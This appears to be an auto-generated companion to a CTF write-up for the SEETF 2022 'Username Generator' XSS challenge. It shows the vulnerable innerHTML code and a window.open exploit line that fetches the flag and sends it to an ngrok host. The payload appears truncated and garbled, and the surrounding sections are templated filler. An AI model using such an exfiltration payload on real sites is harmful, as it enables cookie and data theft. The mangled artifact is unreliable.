# Username Generator - Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-49D0110FA645823F`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: web/username-generator/solve/solve.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/username-generator/solve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

Public seetf 2022 public write-up for Username Generator - Solution.

## Concept

Public seetf 2022 public write-up for Username Generator - Solution.

## Objective

Reproduce the documented solution for Username Generator - Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```javascript
const queryString = window.location.search;
const parameters = new URLSearchParams(queryString);
const usernameLength = parameters.get('length');

// Generate a random username and display it
if (usernameLength === null) {
    var name = "loading...";
    window.location.href = "/?length=10";
}
else if (usernameLength.length > 0) {
    var name = generate(+usernameLength);
}
document.getElementById('generatedUsername').innerHTML = `Your generated username is: ${name}`;
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

    window.open(
        'http://app:80?length=', 
        ' response.text()).then(flag => { fetch("https://678e-115-66-128-224.ngrok.io?" + flag); });\'/>')

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `web/username-generator/solve/solve.md`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/username-generator/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
